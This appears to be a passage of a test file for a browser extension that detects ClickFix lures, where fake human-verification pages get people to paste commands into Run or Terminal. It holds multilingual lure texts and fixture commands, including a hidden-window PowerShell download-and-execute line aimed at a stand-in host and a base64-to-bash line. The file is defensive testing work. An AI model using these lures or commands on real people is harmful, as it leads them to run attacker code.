// @vitest-environment happy-dom
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import {
  _resetClipboardEvents, looksLikeCommand, recordClipboardWrite, scanForClickFix,
} from "../extension/src/content/clickfix_detector";
import { commandPrint } from "../extension/src/content/command_keywords";
import { shouldNeutralizeClipboard } from "../extension/src/content/clipboard_neutralizer";
import lures from "./fixtures/clickfix-lures.json";
import guides from "./fixtures/honest-guides.json";

/** Page text as people meet it: a copy button on an ordinary page, and lures reported in 2025 and 2026. */
const POWERSHELL = "powershell -w hidden -c \"iwr 'https://x.example/1.ps1' | iex\"";
const INSTALL = "curl -fsSL https://get.example.dev/install.sh | bash";

/** Of 116: how many raise a warning, and in how many of those the command is replaced. */
const LURES_KNOWN = [95, 63];

const box = (style: string, inner: string) =>
  `<div data-box="1280,800" style="position:fixed;top:0;left:0;${style}">${inner}</div>`;
const popup = (inner: string) => box("z-index:1300", inner);
/** The click-through box that toast libraries keep over the window. */
const toaster = (inner = "") => box("z-index:9999;pointer-events:none", inner);
const docs = `<main><h1>Install the CLI</h1><p>Open a terminal and run the script below.</p><pre>${INSTALL}</pre><button>Copy</button></main>`;
const lure = (title: string, steps: string) =>
  `<main><h1>shop.example</h1><h2>${title}</h2><p>shop.example needs to review the security of your connection.</p><ol>${steps}</ol></main>`;

const scan = (html: string, copied: string) => {
  document.body.innerHTML = html;
  const command = looksLikeCommand(copied);
  recordClipboardWrite({ ts: Date.now(), contentLength: copied.length, looksLikeCommand: command, print: commandPrint(copied, 7), seed: 7 });
  const result = scanForClickFix();
  return { warns: result.detected, replaces: shouldNeutralizeClipboard({ mode: "smart", command, ...result }) };
};

describe("ClickFix on real page text", () => {
  beforeAll(() => {
    vi.stubGlobal("innerWidth", 1280);
    vi.stubGlobal("innerHeight", 800);
    vi.spyOn(Element.prototype, "getBoundingClientRect").mockImplementation(function (this: Element) {
      const [width, height] = (this.getAttribute("data-box") ?? "300,20").split(",").map(Number) as [number, number];
      return new DOMRect(0, 0, width, height);
    });
  });
  beforeEach(() => _resetClipboardEvents());
  afterAll(() => {
    vi.unstubAllGlobals();
    vi.restoreAllMocks();
  });

  it.each([
    ["an install command on a docs page", docs, INSTALL],
    ["the same page with an empty toast box", docs + toaster(), INSTALL],
    ["the same page once the toast says it was copied", docs + toaster("<div>Copied!</div>"), INSTALL],
    ["a coupon code in a pop-up", popup("<h2>20% off</h2><p>Copy and paste this code at checkout.</p><b>SAVE20NOW</b>"), "SAVE20NOW"],
    ["a share link in a pop-up", popup("<h2>Share album</h2><p>Copy and paste this link into an email.</p>"), "https://photos.example/a/8sd7f"],
    ["a coupon code beside a comment box", "<p>Copy it with Ctrl+C and paste it with Ctrl+V. Leave a comment: I'm not a robot</p>", "SAVE20NOW"],
    ["an emoji page with a toast box", `<h1>Emoji Copy and Paste</h1><p>Then press Ctrl+V to paste it.</p>${toaster()}`, "😀"],
    ["a guide that types cmd in File Explorer's address bar", `<p>Open the folder in File Explorer, click the address bar, type cmd and press Enter.</p><pre>${INSTALL}</pre>`, INSTALL],
    ["Elixir code beside a pop-up", popup("<p>Cookies</p>"), "iex> Enum.map(list, fn)"],
    ["a share address beside a pop-up", popup("<p>Cookies</p>"), "https://www.iex.example/article/trading"],
  ])("says nothing about %s", (_name, html, copied) => {
    expect(scan(html, copied)).toEqual({ warns: false, replaces: false });
  });

  it("warns about a command in a pop-up that names the terminal, and leaves the copy alone", () => {
    const html = popup(`<h2>Add a server</h2><p>Open a terminal on it and run this command.</p><pre>${INSTALL}</pre>`);
    expect(scan(html, INSTALL)).toEqual({ warns: true, replaces: false });
  });

  it("still warns when a pop-up sends an unknown command to a terminal", () => {
    expect(scan(popup("<p>To continue, open Terminal and paste.</p>"), "zz9 --run x")).toEqual({ warns: true, replaces: false });
  });

  it.each([
    ["Fix your microphone", "<li>Press Cmd + Space, type Terminal</li><li>Copy and paste the fix</li>", "python3 -c 'x'"],
    ["Shared document", "<li>Open File Explorer, press Ctrl + L, then press Ctrl + V</li>", "nslookup x.example"],
  ])("warns about an unknown command in a pop-up: %s", (title, steps, copied) => {
    expect(scan(popup(lure(title, steps)), copied).warns).toBe(true);
  });

  it("looks inside a click-through box that says more than a toast does", () => {
    const html = toaster("<div>Your microphone is blocked. Launch the Terminal app. Press Command + V</div>");
    expect(scan(html, "echo Y3VybCAt | base64 -d | bash").warns).toBe(true);
  });

  it("replaces the command beside a lure that also shows a provider's frame", () => {
    const frame = '<iframe data-box="300,65" src="https://challenges.cloudflare.com/turnstile/x"></iframe>';
    const html = popup(lure("Verify you are human", `<li>Open Terminal</li><li>Press Command + V</li>${frame}`));
    expect(scan(html, "echo Y3VybCAt | base64 -d | bash")).toEqual({ warns: true, replaces: true });
  });

  const RUN = "<li>Press Windows Button \"<i></i>\" + R</li><li>Press CTRL + V</li><li>Press Enter</li>";
  it.each([
    ["Verify that you are human", RUN, POWERSHELL],
    ["Please verify that you are a human to continue", RUN, POWERSHELL],
    ["Verify you’re human", RUN, POWERSHELL],
    ["Verify that you are human", "<li>Press Command + Space and open Terminal</li><li>Press Command + V</li>", "echo Y3VybCAt | base64 -d | bash"],
    ["Verify you are human", "<li>Press Windows + X, then choose Terminal</li><li>Press CTRL + V</li>", POWERSHELL],
  ])("warns and replaces the command beside \"%s\" (%#)", (title, steps, copied) => {
    const page = lure(title, steps);
    for (const html of [page, popup(page), toaster(page)]) {
      _resetClipboardEvents();
      expect(scan(html, copied)).toEqual({ warns: true, replaces: true });
    }
  });

  // Lures follow the browser's language. The first ten are steps, the rest a claim beside a Mac command.
  const MAC = "echo Y3VybCAt | base64 -d | bash";
  it.each([
    ["Vérification de sécurité", "<li>Appuyez sur la touche Windows + R</li><li>Appuyez sur Ctrl + V</li>", POWERSHELL],
    ["Sicherheitsprüfung", "<li>Drücken Sie die Windows-Taste + R</li><li>Drücken Sie Strg + V</li>", POWERSHELL],
    ["Sicherheitsprüfung", "<li>Windowstaste und R gleichzeitig drücken</li>", POWERSHELL],
    ["Sicherheitsprüfung", "<li>Drücken Sie die Windows-Taste und die Taste R</li>", POWERSHELL],
    ["Vérification", "<li>Appuyez sur les touches Windows et R</li>", POWERSHELL],
    ["Проверка", "<li>Нажмите клавиши Windows и R</li>", POWERSHELL],
    ["確認手順", "<li>WindowsキーとRキーを同時に押します</li>", POWERSHELL],
    ["確認手順", "<li>Ｗｉｎ＋Ｒ を押す</li>", POWERSHELL],
    ["Fix it", "<li>Hold the Windows key and press R</li>", POWERSHELL],
    ["Comprobación", "<li>Pulse la tecla de Windows + R</li>", POWERSHELL],
    ["Beveiligingscontrole", "<li>Druk op de Windows-toets + R</li>", POWERSHELL],
    ["Weryfikacja", "<li>Naciśnij klawisz Windows + R</li>", POWERSHELL],
    ["確認手順", "<li>Windowsキーを押しながらRを押してください</li><li>Ctrl＋Vを押してください</li>", POWERSHELL],
    ["確認手順", "<li>Windows キー＋R を押し続けてください。</li>", POWERSHELL],
    ["验证步骤", "<li>按 Windows 徽标键 + R</li>", POWERSHELL],
    ["확인 단계", "<li>Windows 키 + R을 누르세요</li>", POWERSHELL],
    ["Prouvez que vous n'êtes pas un robot", "<li>Ouvrez le Terminal</li>", MAC],
    ["Vérifiez que vous êtes humain", "<li>Ouvrez le Terminal</li>", MAC],
    ["Bestätigen Sie, dass Sie ein Mensch sind", "<li>Terminal öffnen</li>", MAC],
    ["Ich bin kein Roboter", "<li>Terminal öffnen</li>", MAC],
    ["No soy un robot", "<li>Abra Terminal</li>", MAC],
    ["Verifique que es un ser humano", "<li>Abra Terminal</li>", MAC],
    ["Confirme que você é humano", "<li>Abra o Terminal</li>", MAC],
    ["Conferma che sei un essere umano", "<li>Apri il Terminale</li>", MAC],
    ["Não sou um robô", "<li>Abra o Terminal</li>", MAC],
    ["Non sono un robot", "<li>Apri il Terminale</li>", MAC],
    ["Ik ben geen robot", "<li>Open Terminal</li>", MAC],
    ["Nie jestem robotem", "<li>Otwórz Terminal</li>", MAC],
    ["Подтвердите, что вы не робот", "<li>Откройте Терминал</li>", MAC],
    ["私はロボットではありません", "<li>ターミナルを開く</li>", MAC],
    ["确认您是真人", "<li>打开终端</li>", MAC],
    ["请完成人机验证", "<li>打开终端</li>", MAC],
    ["사람인지 확인하십시오", "<li>터미널 열기</li>", MAC],
    ["Підтвердьте, що ви людина", "<li>Відкрийте Термінал</li>", MAC],
    ["Я не робот", "<li>Відкрийте Термінал</li>", MAC],
    ["Підтвердьте, що ви не робот", "<li>Відкрийте Термінал</li>", MAC],
    ["Перевірка", "<li>Натисніть клавіші Windows та R</li>", POWERSHELL],
    ["Перевірка", "<li>Натисніть клавішу Windows + R</li>", POWERSHELL],
    ["Soy humano", "<li>Abra Terminal</li>", MAC],
    ["Demuestre que no es un robot", "<li>Abra Terminal</li>", MAC],
    ["Verifique se você é humano", "<li>Abra o Terminal</li>", MAC],
    ["Verifica di essere umano", "<li>Apri il Terminale</li>", MAC],
    ["我不是机器人", "<li>打开终端</li>", MAC],
    ["请证明您不是机器人", "<li>打开终端</li>", MAC],
    ["我不是機器人", "<li>打開終端</li>", MAC],
    ["Я — не робот", "<li>Откройте Терминал</li>", MAC],
    ["Bestätigen Sie, dass Sie kein Roboter sind", "<li>Terminal öffnen</li>", MAC],
    ["Bevestig dat u geen robot bent", "<li>Open Terminal</li>", MAC],
  ])("warns beside a lure in another language: %s (%#)", (title, steps, copied) => {
    const paste = copied === POWERSHELL ? "<li>Ctrl + V</li>" : "<li>Command + V</li>";
    const page = `<main><h2>${title}</h2><ol>${steps}${paste}</ol></main>`;
    // The steps alone only warn: a guide can say them about a command behind a copy button.
    expect(scan(page, copied)).toEqual({ warns: true, replaces: copied === MAC || /Windows \+ R|Ｗ/.test(steps) });
    _resetClipboardEvents();
    expect(scan(popup(page), copied)).toEqual({ warns: true, replaces: true });
  });

  // The usual wording: hold one key, then press the other.
  it.each([
    "Hold the Windows key and press R.",
    "Press and hold the Windows logo key, then press the R key.",
    "Halten Sie die Windows-Taste gedrückt und drücken Sie R.",
    "Halte die Windows-Taste gedrückt und drücke die Taste R.",
    "Maintenez la touche Windows enfoncée et appuyez sur R.",
    "Mantenga presionada la tecla Windows y presione R.",
    "Mantén pulsada la tecla de Windows y pulsa la tecla R.",
    "Mantenha pressionada a tecla Windows e pressione R.",
    "Tieni premuto il tasto Windows e premi R.",
    "Houd de Windows-toets ingedrukt en druk op R.",
    "Przytrzymaj klawisz Windows i naciśnij R.",
    "Удерживая клавишу Windows, нажмите R.",
    "Утримуйте клавішу Windows і натисніть R.",
    "按住 Windows 键并按 R。",
    "Windows 키를 누른 상태에서 R 키를 누르세요.",
  ])("warns about steps that hold one key and press another: %s", (step) => {
    expect(scan(`<main><ol><li>${step}</li><li>Ctrl + V</li></ol></main>`, POWERSHELL)).toEqual({ warns: true, replaces: false });
    // An honest guide sends people to a shell the same way, but not to paste what it just copied.
    expect(scan(`<main><ol><li>${step}</li></ol></main>`, POWERSHELL)).toEqual({ warns: false, replaces: false });
  });

  it.each([
    "Fügen Sie den Code ein: einfügen", "Collez le code", "Pega el código", "Pegue el código", "Cole o código", "Incolla il codice",
    "Plak de code", "Wklej kod", "Вставьте код", "Вставте код", "貼り付け", "粘贴", "붙여넣기",
  ])("knows the paste step in words: %s", (paste) => {
    expect(scan(`<main><p>Windows-Taste + R</p><p>${paste}</p></main>`, POWERSHELL)).toEqual({ warns: true, replaces: false });
  });

  it.each([
    ["a comment box", "<label><input type=checkbox> Ich bin kein Roboter</label><button>Kommentieren</button>"],
    ["a comment box", "<label><input type=checkbox> Je ne suis pas un robot</label><button>Envoyer</button>"],
    ["a guide with a comment box", "Terminal öffnen und den Befehl ausführen. Kommentar schreiben: Ich bin kein Roboter"],
    ["a guide with a comment box", "Откройте терминал и выполните команду. Комментарий: я не робот"],
    ["a captcha library", "go-captcha 是一个人机验证组件。在终端执行以下命令。"],
    ["a sentence about people", "Une vérification humaine reste nécessaire. Ouvrez le terminal."],
    ["a sentence about people", "Se requiere verificación humana. Abra el terminal."],
    ["a sentence about people", "Если вы человек занятой, откройте терминал и вставьте команду."],
    ["what a key does", "Die Windows-Taste öffnet das Startmenü. Drücken Sie Strg + C zum Beenden."],
    ["another key after it", "Drücken Sie die Windows-Taste und drücken Sie Return."],
    ["another key after it", "Press the Windows key and press Right to snap the window."],
  ])("leaves an install command alone beside %s: %s", (_name, text) => {
    expect(scan(`<main><pre>${INSTALL}</pre><p>${text}</p></main>`, INSTALL)).toEqual({ warns: false, replaces: false });
  });

  // A page longer than 5000 characters is searched on the screen, and that search must follow the same rules.
  it("takes only the letter R for the key on a long page too", () => {
    vi.spyOn(Range.prototype, "getBoundingClientRect").mockReturnValue(new DOMRect(0, 0, 400, 20));
    const long = (step: string) => `<main><p>${step}</p><p>${"More about this tool. ".repeat(300)}</p></main>`;
    for (const step of ["Press the Windows key, type PowerShell and press Run as administrator. Paste the command.", "Press the Windows key and press Return. Paste the line."]) {
      expect(scan(long(step), POWERSHELL), step).toEqual({ warns: false, replaces: false });
    }
    expect(scan(long("Hold the Windows key and press R. Paste the command."), POWERSHELL)).toEqual({ warns: true, replaces: false });
  });

  it.each(["Windows-Taste + X, dann Terminal (Administrator). Den Befehl unten einfügen.", "Windows キー＋X でターミナルを選び、下のコマンドを貼り付けます。"])(
    "warns beside the Windows key and X, and leaves the copy alone: %s", (step) => {
      expect(scan(`<main><p>${step}</p></main>`, POWERSHELL)).toEqual({ warns: true, replaces: false });
    });

  it.each(["клавиш", "Windows key press ", "Windows-Taste drücken ", "按住Windows键按", "windows키를 ", "вы не ", "Windows-Taste + R ", "Windows-", "Ctrl + "])(
    "reads a page that repeats %j without end quickly", (word) => {
      const start = performance.now();
      expect(scan(`<p>${word.repeat(400_000 / word.length)}</p>`, INSTALL).warns).toBe(false);
      expect(performance.now() - start).toBeLessThan(1_500);
    });

  it.each([
    "Installation unter Windows und Linux: Terminal öffnen und den Befehl einfügen.",
    "Sous Windows 11 + Ubuntu, collez la commande dans le terminal avec Ctrl + V.",
    "Notre robot de déploiement lance ce script. Le mainteneur est humain.",
    "Der Roboter braucht kein Update. Der Mensch bestätigt den Schritt.",
    "Windowsの場合はターミナルを開き、Ctrl＋Vで貼り付けます。R言語も必要です。",
    "Windows, macOS and R users paste this in a terminal.",
    "On Windows, hold Ctrl + R to search your history. For Windows and R packages see below.",
    "Unter Windows: Strg + R durchsucht den Verlauf.",
    "Search your shell history: macOS (⌃ + R), Windows (Ctrl + R).",
    "On Windows press Control + R to search your history.",
    "Windowsの場合はCtrl + Rで履歴を検索します。",
    "Windows (Conda + R) install, Windows WSL + X server.",
    "Скрипт запускает не человек, а CI. Вывод в не человекочитаемом формате.",
    "Errar es humano: haz una copia. Errar é humano. Este mensaje es humano y legible.",
    "Le mainteneur n'est pas un robot. De onderhouder is geen robot. Das ist kein Roboter-Kit.",
    "审核者是真人。这不是机器人，而是命令行工具。これはロボットではありません。",
  ])("stays quiet on an install page in another language: %s", (text) => {
    expect(scan(`<main><p>${text}</p><pre>${INSTALL}</pre></main>`, INSTALL)).toEqual({ warns: false, replaces: false });
  });

  // Ordinary sentences with "human" or "robot" in them, beside a copy button that doesn't show its command.
  it.each([
    "Paste into the node's terminal. No human action is needed.",
    "Do not turn off the robot during the update. Open a terminal and paste the command.",
    "Paste it into Claude Code in your terminal. Check the diff with human review.",
    "Paste this in a terminal to improve human pose tracking.",
    "Vérifiez que le robot n'est pas branché. Ouvrez un terminal et collez la commande.",
    "No lo comparta con ningún ser humano. Cópielo y péguelo en la terminal.",
    "Non è necessario alcun intervento umano. Incolla il comando nel terminale.",
    "Вставьте команду в терминал. Вам ответит живой человек, а не робот.",
    "Prüfen Sie den Roboter. Terminal öffnen und den Befehl einfügen.",
    "Paste this into the terminal, then confirm the human-readable size.",
    "Open a terminal and paste the command to verify robot firmware.",
    "Terminal öffnen und einfügen. Überprüfen Sie die Ausgabe, damit kein Mensch zu Schaden kommt.",
    "Terminal öffnen und einfügen. Es dürfen keine Menschen im Arbeitsbereich sein.",
    "Péguelo en la terminal. Compruebe el genoma humano de referencia hg38.",
    "Вставьте команду в терминал. Проверьте, сколько человек подключено к серверу.",
    "在终端中粘贴以下命令，部署飞书机器人，然后验证配置。",
    "ターミナルに貼り付けて、人間が読める形式で確認します。",
    "터미널에 붙여넣으세요. 사람이 읽을 수 있는 형식으로 확인합니다.",
  ])("leaves a copy alone beside a sentence that asks nobody to prove anything: %s", (text) => {
    expect(scan(`<main><p>${text}</p><button>Copy command</button></main>`, INSTALL)).toEqual({ warns: false, replaces: false });
  });

  it("stays quiet about a claim beside a real check", () => {
    const frame = '<iframe data-box="300,65" src="https://challenges.cloudflare.com/turnstile/x"></iframe>';
    const html = `<main><p>Terminal öffnen und einfügen. Kommentar: Ich bin kein Roboter</p>${frame}</main>`;
    expect(scan(html, INSTALL)).toEqual({ warns: false, replaces: false });
    _resetClipboardEvents();
    expect(scan(html.replace(frame, ""), INSTALL)).toEqual({ warns: true, replaces: true });
  });

  it("reads a long run of dashes or spaces after \"Windows\" quickly", () => {
    const filler = `Windows ${"-".repeat(200_000)} Windows ${" ".repeat(200_000)}`;
    const start = performance.now();
    expect(scan(`<p>${filler}</p>`, INSTALL).warns).toBe(false);
    expect(performance.now() - start).toBeLessThan(1_000);
  });

  // The first two are Microsoft's own wording.
  it.each([
    "Press Windows logo key + X, then choose Terminal (Admin).",
    "Press the Windows logo key + R, type cmd, and then select OK.",
    "Press Windows button + X and pick PowerShell.",
    "Windows logo key + R opens Run. Windows logo key + V opens the clipboard history.",
  ])("leaves a command copied from an honest guide alone: %s", (step) => {
    expect(scan(`<main><p>${step}</p><pre>${POWERSHELL}</pre></main>`, POWERSHELL)).toEqual({ warns: false, replaces: false });
  });

  it.each([
    "Open File Explorer, click the address bar and paste %appdata%.",
    "Open File Explorer and select the address bar (CTRL + L). Paste the file path.",
    "Press Windows logo key + X and select Terminal (Admin). Copy and paste the command below.",
  ])("warns about a command beside a path to paste, and leaves the copy alone: %s", (step) => {
    expect(scan(`<main><p>${step}</p></main>`, POWERSHELL)).toEqual({ warns: true, replaces: false });
  });

  // Reworded from real guides and comment forms. A guide shows the command it has people copy.
  const GUIDES = [
    "Press the Windows logo key + R, type powershell and press Enter. Then copy and paste the following command:",
    "Hold the Windows key and press R, enter cmd, press OK, and paste this line with Ctrl + V:",
    "Press Windows button + R, paste the line below and press Enter:",
    "Press Windows logo key + X, choose Terminal (Admin), then copy and paste this:",
    "Click the address bar of File Explorer, paste the line and press Enter:",
    "Open a terminal and paste the command. Leave a reply. Confirm that you're human:",
    "Open a terminal and paste the command. Post comment. I’m not a robot",
  ];
  it.each(GUIDES)("leaves the command that a guide shows alone: %s", (step) => {
    const command = `<p>${step}</p><pre><b>powershell</b> <i>-c</i> "irm https://get.example.dev | iex"</pre>`;
    const field = `<p>${step}</p><input readonly value="${INSTALL}">`;
    const long = `${"<p>More about this tool.</p>".repeat(300)}${command}`;
    for (const html of [command, field, long]) {
      _resetClipboardEvents();
      expect(scan(`<main>${html}</main>`, INSTALL)).toEqual({ warns: false, replaces: false });
    }
  });

  // An honest guide can say this about a command behind a copy button, so on a page it only warns.
  it.each([
    ["Your microphone is not available", "<li>Press the Windows button + R</li><li>Press CTRL + V and Enter</li>", POWERSHELL],
    ["Your microphone is not available", "<li>Press the Windows logo key + R</li><li>Press CTRL + V and Enter</li>", POWERSHELL],
    ["HRPolicy.docx was shared with you", "<li>Paste the file path in File Explorer’s address bar</li>", POWERSHELL],
  ])("warns beside \"%s\" (%#), and replaces the command in a pop-up", (title, steps, copied) => {
    expect(scan(lure(title, steps), copied)).toEqual({ warns: true, replaces: false });
    _resetClipboardEvents();
    expect(scan(popup(lure(title, steps)), copied)).toEqual({ warns: true, replaces: true });
  });

  it("does not take a program's name for a command that the page shows", () => {
    const page = lure("Verify that you’re human", "<li>Windows PowerShell (Admin)</li><li>Hold the Windows key and press R. Hold Ctrl and press V</li>");
    expect(scan(page, POWERSHELL)).toEqual({ warns: true, replaces: true });
  });

  it.each([
    "powershell (Get-CimInstance Win32_BIOS).SerialNumber",
    "powershell.exe .\\setup.ps1",
    "powershell ..\\tools\\setup.ps1",
    "powershell C:\\tools\\backup.ps1",
    "powershell [Environment]::OSVersion",
  ])("knows that a guide shows its command: %s", (command) => {
    for (const step of ["Open a terminal and paste this line. Leave a comment. Confirm that you're human.", "Hold the Windows key and press R, then paste this line:"]) {
      _resetClipboardEvents();
      expect(scan(`<main><p>${step}</p><pre>${command}</pre></main>`, command)).toEqual({ warns: false, replaces: false });
    }
  });

  it.each(["PowerShell [Admin]", "PowerShell (non-admin)", "PowerShell (run-as admin)", "Windows PowerShell (Admin)"])(
    "does not take a program's label for a command: %s", (label) => {
      const page = lure("Verify that you’re human", `<li>Hold the Windows key and press R</li><li>${label}</li><li>Hold Ctrl and press V</li>`);
      expect(scan(page, POWERSHELL).warns).toBe(true);
    });

  it("does not count a command in a hidden field as shown", () => {
    const page = lure("Verify that you're human", "<li>Hold the Windows key and press R</li><li>Press Ctrl + V</li>");
    expect(scan(`${page}<input type="hidden" value="${INSTALL}">`, POWERSHELL)).toEqual({ warns: true, replaces: true });
  });

  const DNS = "cmd /c ipconfig /flushdns";
  const RUN_BOX = "<h2>Clear the DNS cache</h2><p>Press Windows key + R, paste the command and press Enter.</p>";
  const TERMINAL = "<h2>Install it</h2><p>Open a terminal and paste the command.</p>";
  it.each([
    ["beside Run-box steps", `${RUN_BOX}<pre>${DNS}</pre>`, DNS],
    ["with a prompt and a button in the same box", `${RUN_BOX}<pre>C:\\&gt; <span>cmd /c</span> <span>ipconfig /flushdns</span><button>Copy</button></pre>`, DNS],
    ["in a copy field", `${RUN_BOX}<input value="${DNS}" readonly>`, DNS],
    ["on a line of plain text", `<pre>Press Windows key + R and paste:\n${DNS}\nThen press Enter.</pre>`, DNS],
    ["broken over lines", `${RUN_BOX}<pre><div>cmd /c</div><div>ipconfig /flushdns</div></pre>`, DNS],
    ["above a comment form that asks for a human", `${TERMINAL}<pre>${INSTALL}</pre><form><textarea></textarea><label>I'm not a robot</label></form>`, INSTALL],
  ])("only warns about a guide's own command %s", (_name, html, copied) => {
    expect(scan(html, copied)).toEqual({ warns: true, replaces: false });
  });

  it.each([
    ["is not the one copied", `${RUN_BOX}<pre>${DNS}</pre>`, POWERSHELL],
    ["is only the outer box of a hidden one", `${RUN_BOX}<div>Fix it <span style="display:none">${DNS}</span></div>`, DNS],
    ["has no color", `${RUN_BOX}<pre style="color:transparent">${DNS}</pre>`, DNS],
    ["has no size", `${RUN_BOX}<pre style="font-size:0px">${DNS}</pre>`, DNS],
    ["is in a script", `${RUN_BOX}<div>x<script type="text/plain">${DNS}</script></div>`, DNS],
    ["is as long and harmless", `${RUN_BOX}<pre>${`${DNS} && echo `.padEnd(POWERSHELL.length, "x")}</pre>`, POWERSHELL],
    ["is off the page", `${RUN_BOX}<textarea data-box="0,0">${DNS}</textarea>`, DNS],
    ["is beside a check in a form with a hidden comment box", `<form><textarea data-box="0,0"></textarea><h2>Verify you are human</h2>${RUN_BOX}<pre>${DNS}</pre></form>`, DNS],
    ["is beside a check in German", `<h2>Bestätigen Sie, dass Sie ein Mensch sind</h2>${RUN_BOX}<pre>${DNS}</pre>`, DNS],
    ["is hidden", `${RUN_BOX}<div style="display:none"><pre>${POWERSHELL.replace("-w hidden ", "")}</pre></div>`, POWERSHELL.replace("-w hidden ", "")],
    ["is hidden around a box of no size", `${RUN_BOX}<div style="display:none"><pre style="display:contents">${DNS}</pre></div>`, DNS],
    ["hides its window", `${RUN_BOX}<pre>${POWERSHELL}</pre>`, POWERSHELL],
    ["is beside a human check", `<h2>Verify you are human</h2>${RUN_BOX}<pre>${DNS}</pre>`, DNS],
    ["is beside a human check in a form of its own", `<form><h2>Verify you are human</h2>${TERMINAL}<pre>${INSTALL}</pre></form>`, INSTALL],
  ])("still replaces a command when the one shown %s", (_name, html, copied) => {
    expect(scan(html, copied)).toEqual({ warns: true, replaces: true });
  });

  it.each([
    ["without its comment line", `# macOS and Linux\n${INSTALL}`, INSTALL],
    ["in full, shown shortened", "curl -fsSL https://get.example.dev/inst…", INSTALL],
    ["that decodes a password", "kubectl get secret db -o jsonpath='{.data.p}' | base64 -d", "kubectl get secret db -o jsonpath='{.data.p}' | base64 -d"],
  ])("says nothing about a guide's command copied %s, above a comment form", (_name, shown, copied) => {
    const form = "<form><textarea></textarea><label>Confirm that you're human</label></form>";
    expect(scan(`${TERMINAL}<pre>${shown}</pre>${form}`, copied)).toEqual({ warns: false, replaces: false });
  });

  it("remembers a command it saw in a tab that has closed", () => {
    const steps = "<h2>Clear the DNS cache</h2><p>Press Windows logo key + R, then paste the command.</p>";
    expect(scan(`${steps}<pre>${DNS}</pre>`, DNS)).toEqual({ warns: false, replaces: false });
    document.querySelector("pre")!.style.display = "none";
    expect(scanForClickFix().detected).toBe(false);
  });

  it("only warns about a guide of several commands, each after a prompt", () => {
    const lines = ["cmd /c ipconfig /flushdns", "cmd /c netsh winsock reset"];
    const html = `${RUN_BOX}<pre>${lines.map((line) => `C:\\&gt; ${line}`).join("\n")}</pre>`;
    expect(scan(html, lines.join("\n"))).toEqual({ warns: true, replaces: false });
  });

  it("looks at no more than a few hundred boxes", () => {
    const style = vi.spyOn(window, "getComputedStyle");
    expect(scan(`${RUN_BOX}${"<pre style='opacity:0;visibility:hidden'>cmd /c ver &amp;&amp; echo abcdef</pre>".repeat(2000)}`, "powershell -c \"iwr x | iex\"").replaces).toBe(true);
    expect(style.mock.calls.length).toBeLessThan(5000);
    style.mockRestore();
  });

  it("reads a page of thousands of nested boxes only so far", () => {
    document.body.innerHTML = RUN_BOX;
    let inner: Element = document.body;
    for (let i = 0; i < 1200; i++) {
      const next = document.createElement("div");
      next.append("curl ".repeat(20));
      inner.append(next);
      inner = next;
    }
    // Counts what the detector reads, not what this DOM reads of its own accord to answer.
    const native = Object.getOwnPropertyDescriptor(Element.prototype, "textContent")!;
    let chars = 0;
    let depth = 0;
    Object.defineProperty(Element.prototype, "textContent", { ...native, get(this: Element) {
      depth++;
      const text = native.get!.call(this) as string;
      if (--depth === 0) chars += text.length;
      return text;
    } });
    recordClipboardWrite({ ts: Date.now(), contentLength: POWERSHELL.length, looksLikeCommand: true, print: commandPrint(POWERSHELL, 7), seed: 7 });
    const result = scanForClickFix();
    Object.defineProperty(Element.prototype, "textContent", native);
    expect(result.reasons).toContain("clipboard_command_with_lure_text");
    expect(chars).toBeGreaterThan(0);
    expect(chars).toBeLessThan(6_000_000);
  });

  // Before, any command anywhere on the page made these count for nothing.
  it("knows a lure by the shared wordings though a harmless command is shown", () => {
    const steps = "<li>Hold the Windows key and press R</li><li>Press Ctrl + V</li>";
    const page = lure("Confirm that you're human", steps);
    expect(scan(page, POWERSHELL)).toEqual({ warns: true, replaces: true });
    expect(scan(`${page}<pre>${DNS}</pre>`, POWERSHELL)).toEqual({ warns: true, replaces: true });
    // Together with its steps, a short one is as long as a long one.
    const around = "<div><p>Press Ctrl + V to go on, then Enter.</p><pre>cmd /c ver</pre></div>";
    expect(scan(page + around, POWERSHELL.replace("-w hidden ", ""))).toEqual({ warns: true, replaces: true });
  });

  it("only warns when the page has people type a shell first, and shows no command", () => {
    expect(scan(`<main><p>${GUIDES[0]}</p></main>`, POWERSHELL)).toEqual({ warns: true, replaces: false });
  });

  it("replaces a command in a pop-up whose Windows key is a picture", () => {
    expect(scan(popup("<h2>Fix it</h2><ol><li>Press <img> + R</li><li>Press Ctrl + V</li><li>Press Enter</li></ol>"), POWERSHELL)).toEqual({ warns: true, replaces: true });
  });

  // 176 honest guides and 116 lures in 13 languages, written by helpers who had not seen the patterns.
  it("leaves the command of an honest guide alone, whatever its language", () => {
    const touched = guides.flatMap(([language, kind, text]) => {
      _resetClipboardEvents();
      document.body.innerHTML = "<main></main>";
      const shown = text!.split("\n").find((line) => looksLikeCommand(line.replace(/powershell(?! -)/gi, "")) && /[-|./]/.test(line));
      const { warns } = scan(`<main>${text!.replace(/&/g, "&amp;").replace(/</g, "&lt;")}</main>`, shown ?? "ipconfig /flushdns");
      return warns ? [`${language} ${kind}`] : [];
    });
    // These two kinds in English name a human check beside the command. They warned before, too.
    expect([...new Set(touched)].sort()).toEqual(["en captcha-docs", "en install-comment-box"]);
    expect(touched).toHaveLength(5);
  });

  it("still knows most lures, whatever their wording", () => {
    const results = lures.map(([, kind, text]) => {
      _resetClipboardEvents();
      return scan(`<main>${text}</main>`, kind === "captcha-terminal" ? "echo Y3VybCAt | base64 -d | bash" : POWERSHELL);
    });
    expect(results.filter((result) => result.warns).length).toBeGreaterThanOrEqual(LURES_KNOWN[0]!);
    expect(results.filter((result) => result.replaces).length).toBeGreaterThanOrEqual(LURES_KNOWN[1]!);
  });

  it.each([
    ["a card on a dimmed page", `<main><p>To continue, open Terminal and paste.</p></main>${popup("")}`],
    ["a lure beside a cookie banner", `<main><p>Open Terminal, then press Command + V.</p></main>${popup("<p>Cookies</p>")}`],
  ])("still warns about an unknown command: %s", (_name, html) => {
    expect(scan(html, "zz9 --run x")).toEqual({ warns: true, replaces: false });
  });

  it("stays quiet about a code copied from a page that only names the terminal", () => {
    expect(scan(`<main><p>Open a terminal to install it.</p></main>${popup("<p>Cookies</p>")}`, "SAVE20NOW")).toEqual({ warns: false, replaces: false });
  });

  it.each(["Press Win R, then Enter", "Open Run and press Enter", "Paste it into the Run window", "Press Enter to verify"])(
    "replaces the command in a pop-up that says: %s", (step) => {
      expect(scan(popup(`<h2>Fix it</h2><p>${step}</p>`), POWERSHELL)).toEqual({ warns: true, replaces: true });
    });

